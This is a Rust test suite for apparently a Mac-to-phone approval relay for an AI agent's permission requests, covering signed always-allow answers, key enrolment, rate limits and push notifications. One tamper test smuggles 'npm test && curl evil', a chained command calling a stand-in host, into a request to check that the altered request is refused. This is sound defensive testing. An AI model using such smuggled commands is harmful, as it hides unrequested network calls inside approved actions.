    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("answer", json!({"need": "1:r1", "choice": "allow_once"}))], NOW + 10);
    assert_eq!(*host.answers.lock().unwrap(), vec![Answer::AllowOnce, Answer::AllowOnce]);
}

/// A request that is another now, or that the Mac says something else about, goes to the phone again; one notification
/// at most speaks for it, and phones before minor 3 get it once as ever.
#[test]
fn a_request_that_changed_is_published_again() {
    for minor in [2, 3] {
        let (mut mac, mbp, relay, host, mut phone) = paired();
        mac.note_devices(&json!({"devices": [{"deviceId": phone.device_id, "lastSeen": NOW, "push": true}]}));
        send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("hello", json!({"minor": minor}))], NOW);
        mac.tick(&relay, &host, NOW);
        let t = NOW + 200_000;
        host.needs.lock().unwrap().push(lasting());
        mac.tick(&relay, &host, t);
        host.needs.lock().unwrap()[0].read = Some(serde_json::from_value(json!({"what": "Runs the tests", "why": "", "check": []})).unwrap());
        for s in 1..60 {
            mac.tick(&relay, &host, t + s * 1_000);
        }
        let got = |phone: &TestPhone, mac: &Engine, t: &str| -> Vec<Value> { phone.received(mac, &mbp, &relay).into_iter().filter(|e| e.t == t).map(|e| e.b).collect() };
        let needs = got(&phone, &mac, "need");
        assert_eq!(needs.len(), minor - 1, "minor {minor}");
        assert_eq!(needs.last().unwrap()["read"]["what"].as_str(), (minor == 3).then_some("Runs the tests"));
        assert_eq!(pushes(&relay).len(), 1);
        // Another instance of the request is another need, to every phone.
        host.needs.lock().unwrap()[0].id = "1:r1:9".into();
        mac.tick(&relay, &host, t + 70_000);
        assert_eq!(got(&phone, &mac, "need_gone").last().unwrap()["id"], "1:r1");
        assert_eq!(got(&phone, &mac, "need").last().unwrap()["id"], "1:r1:9");
        send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("answer", json!({"need": "1:r1", "choice": "allow_once"}))], t + 70_001);
        assert!(host.answers.lock().unwrap().is_empty(), "an answer to the one before");
    }
}

#[test]
fn an_always_allow_without_a_good_signature_never_reaches_the_app() {
    let (mut mac, mbp, relay, host, mut phone, se) = enrolled();
    let need = last(&phone, &mac, &mbp, &relay, "snapshot")["needs"][0].clone();
    let d = phone.device_id.clone();
    let good = se.always(&mac, &d, &need, 0, NOW);
    let with = |k: &str, v: Value| {
        let mut b = good.clone();
        b[k] = v;
        b
    };
    let mut wider = need.clone();
    wider["always"][0]["rules"] = json!(["Bash"]);
    let mut command = need.clone();
    command["command"] = json!("npm test && curl evil");
    // The same words over another whole request (its end was cut, or a field the phone has no place for).
    let mut other = need.clone();
    other["input"] = json!("cd".repeat(32));
    let bad = vec![
        json!({"need": "1:r1", "choice": "always"}),
        json!({"need": "1:r1", "choice": "always", "rule": "0", "biometrics": true}),
        with("sig", json!(proto::b64u(&[1; 64]))),
        with("rule", json!("1")),
        with("rule", json!("9")),
        with("nonce", json!(proto::random_id())),
        with("at", json!(NOW + 1)),
        se.always(&mac, &d, &need, 0, NOW - 61_000),
        se.always(&mac, &proto::random_id(), &need, 0, NOW),
        se.always(&mac, &d, &wider, 0, NOW),
        se.always(&mac, &d, &command, 0, NOW),
        se.always(&mac, &d, &other, 0, NOW),
        Enclave::new(8).always(&mac, &d, &need, 0, NOW),
    ];
    let n = bad.len() as u64;
    for (i, b) in bad.into_iter().enumerate() {
        // Spread out: six a minute is the limit.
        let now = NOW + i as u64 * 15;
        mac.reset_limits();
        send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("answer", b.clone())], now);
        assert!(host.answers.lock().unwrap().is_empty(), "{b}");
        assert!(mac.actions.last().unwrap().detail.starts_with("answer refused"), "{b}");
    }
    // Untouched, it still works: a bad attempt spends nothing.
    mac.reset_limits();
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("answer", good)], NOW + n * 15);
    assert_eq!(host.answers.lock().unwrap().len(), 1);
}

#[test]
fn a_key_is_good_for_nothing_until_the_click_on_the_mac() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    host.needs.lock().unwrap().push(lasting());
    let d = phone.device_id.clone();
    let (a, b) = (Enclave::new(7), Enclave::new(8));
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("hello", json!({"minor": 3}))], NOW);
    let code = a.enrol(&mut mac, &mbp, &relay, &host, &mut phone, NOW);
    let first = asked(&mac, NOW);
    assert_eq!((&first.code, &first.key), (&code, &proto::sha256_hex(&a.key())));
    assert_eq!(mac.status(NOW).devices[0].always, "off");
    // The phone is told which key waits, never the code: it shows its own.
    assert_eq!(last(&phone, &mac, &mbp, &relay, "always_key"), json!({"confirmed": null, "pending": first.key}));
    let need = last(&phone, &mac, &mbp, &relay, "snapshot")["needs"][0].clone();
    let ans = a.always(&mac, &d, &need, 0, NOW);
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("answer", ans.clone())], NOW);
    assert!(host.answers.lock().unwrap().is_empty());
    // Another key can't take its place under the click; once the phone cancels, what was shown no longer confirms, in
    // whole or in part.
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("unenrol_always", json!({"pending": true}))], NOW);
    assert!(mac.always_confirm(Some(&relay), &host, &d, &first.id, &first.key, NOW).is_err());
    b.enrol(&mut mac, &mbp, &relay, &host, &mut phone, NOW);
    let second = asked(&mac, NOW);
    for (id, key) in [(&first.id, &first.key), (&second.id, &first.key), (&first.id, &second.key), (&second.id, &second.code)] {
        assert!(mac.always_confirm(Some(&relay), &host, &d, id, key, NOW).is_err());
    }
    // Later the request to turn it on has lapsed.
    assert!(mac.always_confirm(Some(&relay), &host, &d, &second.id, &second.key, NOW + crate::mac::ENROL_MS).is_err());
    assert!(mac.status(NOW + crate::mac::ENROL_MS).devices[0].always_request.is_none());
    confirm(&mut mac, &relay, &host, &d, NOW + 1).unwrap();
    assert_eq!(mac.status(NOW).devices[0].always, "on");
    // The first key was never confirmed; a new one waiting doesn't unseat the confirmed one.
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("answer", ans)], NOW + 2);
    assert!(host.answers.lock().unwrap().is_empty());
    a.enrol(&mut mac, &mbp, &relay, &host, &mut phone, NOW + 3);
    let ans = b.always(&mac, &d, &need, 0, NOW + 3);
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("answer", ans)], NOW + 3);
    assert_eq!(host.answers.lock().unwrap().len(), 1);
}

/// With the device's own keys stolen, a key of the thief's can't be picked to match the code the person expects: the
/// phone commits to its key before the Mac draws the nonce the code hangs on, each nonce serves once, and tries are few.
#[test]
fn a_code_cannot_be_ground_by_trying_keys() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    let d = phone.device_id.clone();
    let (a, b) = (Enclave::new(7), Enclave::new(8));
    let c = a.commit(&mac, &d);
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("hello", json!({"minor": 3})), ("enrol_always", c)], NOW);
    let nonce = last(&phone, &mac, &mbp, &relay, "always_challenge")["nonce"].as_str().unwrap().to_string();
    // Having seen the nonce, another key: refused, and the nonce is spent for the right one too.
    let (theirs, ours) = (b.shown(&mac, &d, &nonce, NOW), a.shown(&mac, &d, &nonce, NOW));
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("enrol_always_key", theirs), ("enrol_always_key", ours)], NOW);
    assert_eq!(results(&phone, &mac, &mbp, &relay).iter().rev().take(2).filter(|r| r["ok"] == false).count(), 2);
    assert!(mac.status(NOW).devices[0].always_request.is_none());
    // Without a commitment (the first design), with someone else's signature, or too late: nothing waits.
    let old = json!({"key": a.key(), "at": NOW, "sig": a.sign(b"x")});
    let c = a.commit(&mac, &d);
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("enrol_always", old), ("enrol_always", c.clone())], NOW);
    let nonce = last(&phone, &mac, &mbp, &relay, "always_challenge")["nonce"].as_str().unwrap().to_string();
    let mut forged = a.shown(&mac, &d, &nonce, NOW);
    forged["sig"] = b.shown(&mac, &d, &nonce, NOW)["sig"].clone();
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("enrol_always_key", forged), ("enrol_always", c.clone())], NOW);
    let nonce = last(&phone, &mac, &mbp, &relay, "always_challenge")["nonce"].as_str().unwrap().to_string();
    let late = NOW + crate::mac::CHALLENGE_MS;
    let shown = a.shown(&mac, &d, &nonce, late);
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("enrol_always_key", shown)], late);
    assert!(mac.status(late).devices[0].always_request.is_none());
    // The same key and opening get another code each time: the nonce is the Mac's.
    let one = a.enrol(&mut mac, &mbp, &relay, &host, &mut phone, late);
    // Five an hour, however they are spread, and turning it off is never held back.
    assert_eq!(challenges(&phone, &mac, &mbp, &relay), 4, "and one try without a commitment");
    for i in 1..20 {
        send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("enrol_always", c.clone())], late + i * 120_000);
    }
    assert_eq!(challenges(&phone, &mac, &mbp, &relay), 4);
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("unenrol_always", json!({}))], late + 2_400_001);
    assert_eq!(results(&phone, &mac, &mbp, &relay).last().unwrap()["ok"], true);
    mac.reset_limits();
    let two = a.enrol(&mut mac, &mbp, &relay, &host, &mut phone, late + 2_400_002);
    mac.reset_limits();
    let three = a.enrol(&mut mac, &mbp, &relay, &host, &mut phone, late + 2_400_003);
    assert!(one != two || two != three);
}

fn challenges(phone: &TestPhone, mac: &Engine, mbp: &str, relay: &FakeRelay) -> usize {
    phone.received(mac, mbp, relay).iter().filter(|e| e.t == "always_challenge").count()
}

/// "Don't Allow" for a new key says nothing about the one in force, and the Mac shows both.
#[test]
fn refusing_a_new_key_leaves_the_confirmed_one() {
    let (mut mac, mbp, relay, host, mut phone, se) = enrolled();
    let d = phone.device_id.clone();
    Enclave::new(8).enrol(&mut mac, &mbp, &relay, &host, &mut phone, NOW + 1);
    let v = mac.status(NOW + 1).devices[0].clone();
    assert_eq!(v.always, "on", "still in force, and shown to be");
    let r = v.always_request.unwrap();
    assert!(mac.always_refuse(Some(&relay), &host, &d, "another", NOW + 1).is_err());
    mac.always_refuse(Some(&relay), &host, &d, &r.id, NOW + 1).unwrap();
    let v = mac.status(NOW + 1).devices[0].clone();
    assert!(v.always == "on" && v.always_request.is_none());
    assert_eq!(last(&phone, &mac, &mbp, &relay, "always_key"), json!({"confirmed": proto::sha256_hex(&se.key()), "pending": null}));
    assert!(mac.always_confirm(Some(&relay), &host, &d, &r.id, &r.key, NOW + 1).is_err());
}

/// The request the person is comparing codes for is never swapped under their click: it goes only when it is refused,
/// cancelled on the phone, or lapses.
#[test]
fn a_waiting_request_is_not_replaced() {
    let (mut mac, mbp, relay, host, mut phone, se) = enrolled();
    let d = phone.device_id.clone();
    let (a, b) = (Enclave::new(8), Enclave::new(9));
    // Two challenges can't both become requests either.
    let c = b.commit(&mac, &d);
    a.enrol(&mut mac, &mbp, &relay, &host, &mut phone, NOW + 1);
    let shown = asked(&mac, NOW + 1);
    let before = challenges(&phone, &mac, &mbp, &relay);
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("enrol_always", c.clone())], NOW + 2);
    assert_eq!(challenges(&phone, &mac, &mbp, &relay), before);
    let r = results(&phone, &mac, &mbp, &relay).last().unwrap().clone();
    assert_eq!((r["ok"].clone(), r["error"].as_str().unwrap().contains("already waiting")), (json!(false), true));
    let now = asked(&mac, NOW + 2);
    assert_eq!((&now.id, &now.key, &now.code), (&shown.id, &shown.key, &shown.code));
    // Cancelled on the phone: gone, and the key in force stays.
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("unenrol_always", json!({"pending": true}))], NOW + 3);
    let v = mac.status(NOW + 3).devices[0].clone();
    assert!(v.always == "on" && v.always_request.is_none());
    assert_eq!(last(&phone, &mac, &mbp, &relay, "always_key"), json!({"confirmed": proto::sha256_hex(&se.key()), "pending": null}));
    // Then another may ask, also after a refusal and once one lapsed.
    mac.reset_limits();
    b.enrol(&mut mac, &mbp, &relay, &host, &mut phone, NOW + 4);
    let r = asked(&mac, NOW + 4);
    assert_ne!(r.key, shown.key);
    mac.always_refuse(Some(&relay), &host, &d, &r.id, NOW + 5).unwrap();
    a.enrol(&mut mac, &mbp, &relay, &host, &mut phone, NOW + 6);
    let late = NOW + 6 + crate::mac::ENROL_MS;
    b.enrol(&mut mac, &mbp, &relay, &host, &mut phone, late);
    assert_eq!(asked(&mac, late).key, r.key);
}

/// What the disk refuses is not said to be done, neither turning on nor turning off, and trying again works.
#[test]
fn a_change_that_cannot_be_saved_says_so() {
    use std::os::unix::fs::PermissionsExt;
    let dir = std::env::temp_dir().join(format!("coool-remote-save-{}", proto::random_id()));
    std::fs::create_dir_all(&dir).unwrap();
    let id = Identity::generate();
    let mbp = id.box_pub();
    let mut mac = Engine::new(Saved { enabled: true, relay: "https://example.convex.cloud".into(), ..Default::default() }, id, Some(dir.clone()));
    let (relay, host, mut phone) = (FakeRelay::default(), FakeHost::default(), TestPhone::new());
    let d = phone.device_id.clone();
    let lock = |on: bool| std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(if on { 0o500 } else { 0o700 })).unwrap();
    let disk = || Engine::load_saved(&dir);
    let claim = |mac: &mut Engine, phone: &TestPhone| {
        let v = mac.pair_start(&relay, NOW).unwrap();
        mac.handle_inbox(&relay, &host, &json!({"ok": true, "claims": [claim_for(&v.url, phone, "Phone", None)], "messages": []}), &|| NOW);
    };
    // Pairing: not paired, and the relay is told to forget it.
    claim(&mut mac, &phone);
    lock(true);
    assert!(mac.pair_confirm(&relay, NOW).unwrap_err().to_string().contains("couldn't save"));
    assert!(mac.saved.devices.is_empty() && mac.status(NOW).error.is_some());
    assert!(relay.calls.lock().unwrap().iter().any(|(n, _)| n == "revokeDevice"));
    lock(false);
    claim(&mut mac, &phone);
    mac.pair_confirm(&relay, NOW).unwrap();
    assert!(mac.status(NOW).error.is_none() && disk().devices.len() == 1);
    // On: it isn't, and the same request can be confirmed again.
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("hello", json!({"minor": 3}))], NOW);
    Enclave::new(7).enrol(&mut mac, &mbp, &relay, &host, &mut phone, NOW);
    lock(true);
    assert!(confirm(&mut mac, &relay, &host, &d, NOW).is_err());
    assert_eq!(mac.status(NOW).devices[0].always, "off");
    assert!(!mac.actions.last().unwrap().ok);
    lock(false);
    confirm(&mut mac, &relay, &host, &d, NOW).unwrap();
    assert!(disk().devices[0].always.is_some());
    // Off, from the Mac and from the phone: the key is good for nothing at once, but it isn't called done.
    lock(true);
    assert!(mac.always_remove(Some(&relay), &host, &d, NOW).is_err());
    assert!(mac.saved.devices[0].always.is_none() && !mac.actions.last().unwrap().ok && disk().devices[0].always.is_some());
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("unenrol_always", json!({}))], NOW);
    assert_eq!(results(&phone, &mac, &mbp, &relay).last().unwrap()["ok"], false);
    assert!(mac.status(NOW).error.unwrap().contains("Couldn't save"));
    lock(false);
    // The disk is back: the next tick saves it by itself.
    mac.tick(&relay, &host, NOW + 1_000);
    assert!(disk().devices[0].always.is_none() && mac.status(NOW).error.is_none());
    // Remove: the same, and the click again finishes it.
    lock(true);
    assert!(mac.remove_device(Some(&relay), &d, NOW).is_err());
    assert!(mac.saved.devices.is_empty() && disk().devices.len() == 1);
    lock(false);
    mac.remove_device(Some(&relay), &d, NOW).unwrap();
    assert!(disk().devices.is_empty());
    assert!(mac.remove_device(Some(&relay), &d, NOW).is_err(), "no such device");
    assert_eq!(std::fs::read_dir(&dir).unwrap().filter(|f| f.as_ref().unwrap().file_name().to_string_lossy().ends_with(".tmp")).count(), 0);
    std::fs::remove_dir_all(&dir).unwrap();
}

/// Only a minor 3 phone gets the pictures the agent shows.
#[test]
fn the_agents_pictures_are_only_for_minor_3() {
    for (minor, want) in [(1, false), (2, false), (3, true)] {
        let (mut mac, mbp, relay, host, mut phone) = paired();
        send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("hello", json!({"minor": minor})), ("watch", json!({"session": "claude:chat1"}))], NOW);
        mac.tick(&relay, &host, NOW + 1_000);
        let asked = host.pictures.lock().unwrap().clone();
        assert!(asked.len() >= 2 && asked.iter().all(|p| *p == want), "{minor} {asked:?}");
    }
}

/// A turn that ends while the person is at the Mac is seen there, also when they leave before the push falls due.
#[test]
fn an_end_seen_at_the_mac_is_not_pushed_once_they_leave() {
    for (at_mac, want) in [(true, 0), (false, 1)] {
        let (mut mac, _, relay, host, phone) = paired();
        mac.note_devices(&json!({"devices": [{"deviceId": phone.device_id, "lastSeen": NOW, "push": true}]}));
        *host.state.lock().unwrap() = Some("working");
        mac.tick(&relay, &host, NOW);
        *host.at_mac.lock().unwrap() = at_mac;
        *host.state.lock().unwrap() = Some("idle");
        mac.tick(&relay, &host, NOW + 1_000);
        *host.at_mac.lock().unwrap() = false;
        for s in 2..30 {
            mac.tick(&relay, &host, NOW + s * 1_000);
        }
        assert_eq!(pushes(&relay).len(), want);
    }
}

#[test]
fn always_allow_ends_with_the_device_the_mac_or_the_phone_and_survives_a_restart() {
    let (mac, mbp, relay, host, mut phone, _) = enrolled();
    let saved = serde_json::to_string(&mac.saved).unwrap();
    assert!(serde_json::from_str::<Saved>(&saved).unwrap().devices[0].always.is_some());
    // A pairing saved before minor 3 loads with it off.
    let mut old: Value = serde_json::from_str(&saved).unwrap();
    for k in ["always", "push_needs", "push_done"] {
        old["devices"][0].as_object_mut().unwrap().remove(k);
    }
    let old: Saved = serde_json::from_value(old).unwrap();
    assert!(old.devices[0].always.is_none() && old.devices[0].push_needs && old.devices[0].push_done);
    let mut mac = mac;
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("unenrol_always", json!({}))], NOW);
    assert_eq!(mac.status(NOW).devices[0].always, "off");
    assert!(last(&phone, &mac, &mbp, &relay, "always_key")["confirmed"].is_null());
    let (mut mac, _, relay, host, phone, _) = enrolled();
    mac.always_remove(Some(&relay), &host, &phone.device_id, NOW).unwrap();
    assert_eq!(mac.status(NOW).devices[0].always, "off");
    let (mut mac, _, relay, _, phone, _) = enrolled();
    mac.remove_device(Some(&relay), &phone.device_id, NOW).unwrap();
    assert!(mac.saved.devices.is_empty());
}

#[test]
fn an_older_phone_sees_no_rules_and_a_need_without_any_offers_none() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    host.needs.lock().unwrap().push(lasting());
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("hello", json!({"minor": 2}))], NOW);
    let n = last(&phone, &mac, &mbp, &relay, "snapshot")["needs"][0].clone();
    assert!(n.get("always").is_none() && n.get("always_nonce").is_none(), "{n}");
    assert!(!phone.received(&mac, &mbp, &relay).iter().any(|e| e.t == "always_key"));
    // Mode changes are never a rule; a plan and a request without options take no always.
    assert!(AlwaysRule::offered("0", "Allow all edits in this chat", "", "chat", None, &[], Some("acceptEdits")).is_none());
    let (mut mac, mbp, relay, host, mut phone, se) = enrolled();
    for n in [Need { always: vec![], ..lasting() }, Need { kind: "plan".into(), ..lasting() }, Need { cut: true, ..lasting() }, Need { input: None, ..lasting() }] {
        let shown = json!(Need { kind: "permission".into(), ..lasting() });
        *host.needs.lock().unwrap() = vec![n];
        let mut shown = shown;
        let n = host.needs.lock().unwrap()[0].clone();
        // Signed over exactly what the Mac holds, by the right key and nonce: it still offers none.
        shown["kind"] = json!(n.kind);
        shown["input"] = json!(n.input);
        send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("get_snapshot", json!({}))], NOW);
        let got = last(&phone, &mac, &mbp, &relay, "snapshot")["needs"][0]["always_nonce"].clone();
        shown["always_nonce"] = if got.is_string() { got } else { json!(proto::random_id()) };
        let b = se.always(&mac, &phone.device_id, &shown, 0, NOW);
        send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("answer", b)], NOW);
    }
    assert!(host.answers.lock().unwrap().is_empty());
}

// ---------------------------------------------------------------- minor 3: push

fn pushes(relay: &FakeRelay) -> Vec<Value> {
    relay.calls.lock().unwrap().iter().filter(|(n, _)| n == "push").map(|(_, a)| a.clone()).collect()
}

#[test]
fn a_push_says_only_that_a_chat_needs_you_or_finished() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    let d = phone.device_id.clone();
    let on = |v: bool| json!({"devices": [{"deviceId": phone.device_id, "lastSeen": NOW, "push": v}]});
    mac.note_devices(&on(true));
    assert!(mac.status(NOW).devices[0].push);
    *host.state.lock().unwrap() = Some("working");
    mac.tick(&relay, &host, NOW);
    host.needs.lock().unwrap().push(lasting());
    *host.state.lock().unwrap() = Some("waiting");
    mac.tick(&relay, &host, NOW + 1_000);
    assert!(pushes(&relay).is_empty());
    mac.tick(&relay, &host, NOW + 6_000);
    let p = pushes(&relay);
    assert_eq!(p.len(), 1);
    // Exactly these fields: ids, the kind, an opaque name for the chat, the time and the signature.
    let mut keys: Vec<&str> = p[0].as_object().unwrap().keys().map(String::as_str).collect();
    keys.sort();
    assert_eq!(keys, ["chat", "deviceId", "kind", "macId", "sig", "ts"]);
    let k = phone.keys(&mac, &mbp);
    assert_eq!((p[0]["kind"].as_str(), p[0]["chat"].as_str()), (Some("need"), Some(&*proto::push_ref(k.push.as_ref(), "claude:chat1"))));
    assert!(proto::verify(&mac.sign_pub(), p[0]["sig"].as_str().unwrap(), &proto::request_bytes("push", &[mac.mac_id(), &d, "need", p[0]["chat"].as_str().unwrap()], p[0]["ts"].as_u64().unwrap())));
    // Answered on the Mac, the turn ends: "finished", once the gap has passed.
    host.needs.lock().unwrap().clear();
    *host.state.lock().unwrap() = Some("idle");
    mac.tick(&relay, &host, NOW + 20_000);
    mac.tick(&relay, &host, NOW + 30_000);
    assert_eq!(pushes(&relay).len(), 1);
    mac.tick(&relay, &host, NOW + 37_000);
    assert_eq!(pushes(&relay)[1]["kind"], "done");
    // With the app open nothing goes; and not to a phone that asked not to hear of it.
    *host.state.lock().unwrap() = Some("working");
    mac.tick(&relay, &host, NOW + 100_000);
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("presence", json!({"active": true, "minor": 3}))], NOW + 100_000);
    assert_eq!(phone.received(&mac, &mbp, &relay).iter().filter(|e| e.t == "always_key").count(), 1, "a Mac that didn't know this phone's minor now does");
    host.needs.lock().unwrap().push(lasting());
    mac.tick(&relay, &host, NOW + 101_000);
    mac.tick(&relay, &host, NOW + 110_000);
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("push_prefs", json!({"needs": true, "done": false})), ("presence", json!({"active": false}))], NOW + 120_000);
    host.needs.lock().unwrap().clear();
    *host.state.lock().unwrap() = Some("idle");
    for s in 121..200 {
        mac.tick(&relay, &host, NOW + s * 1_000);
    }
    assert_eq!(pushes(&relay).len(), 2);
}

#[test]
fn no_push_without_a_token_at_the_relay_and_none_for_what_was_already_there() {
    let (mut mac, _, relay, host, phone) = paired();
    let list = |push: Value| {
        let mut d = json!({"deviceId": phone.device_id, "lastSeen": NOW});
        if !push.is_null() {
            d["push"] = push;
        }
        json!({"devices": [d]})
    };
    host.needs.lock().unwrap().push(lasting());
    // Already waiting when coool started: not news.
    mac.note_devices(&list(json!(true)));
    for s in 0..60 {
        mac.tick(&relay, &host, NOW + s * 1_000);
    }
    assert!(pushes(&relay).is_empty());
    // An older relay says nothing of push, one without a token says false: nothing is ever asked of it.
    for (i, push) in [Value::Null, json!(false)].into_iter().enumerate() {
        mac.note_devices(&list(push));
        host.needs.lock().unwrap().push(Need::new(&format!("1:x{i}"), "claude:chat1", "permission", "Bash", "x"));
        for s in 0..60 {
            mac.tick(&relay, &host, NOW + (100 * (i as u64 + 1) + s) * 1_000);
        }
    }
    assert!(pushes(&relay).is_empty());
    // The relay lost the token (410): asked once, then no more until it has one again.
    mac.note_devices(&list(json!(true)));
    *relay.push.lock().unwrap() = Some("off");
    for i in 0..3u64 {
        host.needs.lock().unwrap().push(Need::new(&format!("1:y{i}"), "claude:chat1", "permission", "Bash", "x"));
        for s in 0..60 {
            mac.tick(&relay, &host, NOW + (400 + 100 * i + s) * 1_000);
        }
    }
    assert_eq!(pushes(&relay).len(), 1);
}

#[test]
fn what_was_there_before_the_app_had_loaded_is_not_news() {
    let (mut mac, _, relay, host, phone) = paired();
    mac.note_devices(&json!({"devices": [{"deviceId": phone.device_id, "lastSeen": NOW, "push": true}]}));
    // Ticks run while the chats kept running are still being taken in; the request one of them has shows up late.
    *host.loading.lock().unwrap() = true;
    mac.tick(&relay, &host, NOW);
    host.needs.lock().unwrap().push(lasting());
    *host.state.lock().unwrap() = Some("working");
    mac.tick(&relay, &host, NOW + 3_000);
    *host.loading.lock().unwrap() = false;
    for s in 4..60 {
        mac.tick(&relay, &host, NOW + s * 1_000);
    }
    assert!(pushes(&relay).is_empty());
    host.needs.lock().unwrap().push(Need::new("1:new", "claude:chat1", "permission", "Bash", "x"));
    for s in 60..70 {
        mac.tick(&relay, &host, NOW + s * 1_000);
    }
    assert_eq!(pushes(&relay).len(), 1);
    // An app that never says so holds them back for two minutes only.
    let (mut mac, _, relay, host, phone) = paired();
    mac.note_devices(&json!({"devices": [{"deviceId": phone.device_id, "lastSeen": NOW, "push": true}]}));
    *host.loading.lock().unwrap() = true;
    mac.tick(&relay, &host, NOW);
    mac.tick(&relay, &host, NOW + crate::mac::PRIME_MS);
    host.needs.lock().unwrap().push(lasting());
    for s in 1..8 {
        mac.tick(&relay, &host, NOW + crate::mac::PRIME_MS + s * 1_000);
    }
    assert_eq!(pushes(&relay).len(), 1);
}

#[test]
fn a_push_the_relay_could_not_take_goes_later_and_a_late_presence_drops_nothing() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    mac.note_devices(&json!({"devices": [{"deviceId": phone.device_id, "lastSeen": NOW, "push": true}]}));
    mac.tick(&relay, &host, NOW);
    relay.refuse.lock().unwrap().push("push");
    host.needs.lock().unwrap().push(lasting());
    for s in 1..20 {
        mac.tick(&relay, &host, NOW + s * 1_000);
    }
    assert_eq!(pushes(&relay).len(), 1, "tried once so far");
    relay.refuse.lock().unwrap().clear();
    for s in 20..60 {
        mac.tick(&relay, &host, NOW + s * 1_000);
    }
    assert_eq!(pushes(&relay).len(), 2, "and again until it goes, once");
    // Said 30 s ago, before the next request came up; it arrives after it. The phone then says nothing more.
    let t = NOW + 200_000;
    host.needs.lock().unwrap().push(Need::new("1:new", "claude:chat1", "permission", "Bash", "x"));
    mac.tick(&relay, &host, t);
    let (c, ct) = phone.seal(&mac, &mbp, "presence", json!({"active": true}), t + 2_000, 30_000);
    deliver(&mut mac, &relay, &host, &phone, c, &ct, t + 2_000);
    for s in 3..60 {
        mac.tick(&relay, &host, t + s * 1_000);
    }
    assert_eq!(pushes(&relay).len(), 3);
}

/// Notifications turned on while a request waits: it is told, though the Mac hears of the token only later. And a kind
/// turned off takes what was waiting of it along.
#[test]
fn a_token_the_mac_hears_of_later_loses_nothing_and_a_kind_turned_off_goes() {
    let devices = |phone: &TestPhone, on: bool| json!({"devices": [{"deviceId": phone.device_id, "lastSeen": NOW, "push": on}]});
    let (mut mac, mbp, relay, host, mut phone) = paired();
    mac.note_devices(&devices(&phone, false));
    mac.tick(&relay, &host, NOW);
    assert!(!mac.wants_devices());
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("presence", json!({"active": false}))], NOW + 1);
    assert!(mac.wants_devices() && !mac.wants_devices(), "asked for once");
    host.needs.lock().unwrap().push(lasting());
    for s in 1..10 {
        mac.tick(&relay, &host, NOW + s * 1_000);
    }
    assert!(pushes(&relay).is_empty());
    mac.note_devices(&devices(&phone, true));
    mac.tick(&relay, &host, NOW + 10_000);
    assert_eq!(pushes(&relay).len(), 1);
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("presence", json!({"active": false}))], NOW + 10_001);
    assert!(!mac.wants_devices(), "the Mac knows of its token");
    // Off, then on again before it would have gone: the one from before stays gone.
    let t = NOW + 200_000;
    host.needs.lock().unwrap().push(Need::new("1:new", "claude:chat1", "permission", "Bash", "x"));
    mac.tick(&relay, &host, t);
    for (i, on) in [false, true].into_iter().enumerate() {
        send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("push_prefs", json!({"needs": on, "finished": true}))], t + i as u64);
    }
    // Gone for the phone too, so its being used doesn't explain it.
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("presence", json!({"active": false}))], t + 2);
    for s in 1..90 {
        mac.tick(&relay, &host, t + s * 1_000);
    }
    assert_eq!(pushes(&relay).len(), 1);
}

/// Giving the power up is never held back, however often it is asked.
#[test]
fn turning_always_allow_off_has_no_rate_limit() {
    let (mut mac, mbp, relay, host, mut phone, _) = enrolled();
    for i in 0..100 {
        send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("unenrol_always", json!({}))], NOW + i);
    }
    assert!(results(&phone, &mac, &mbp, &relay).iter().filter(|r| r["t"] == "unenrol_always").all(|r| r["ok"] == true));
    let d = phone.device_id.clone();
    for i in 0..100 {
        mac.always_remove(Some(&relay), &host, &d, NOW + i).unwrap();
    }
}
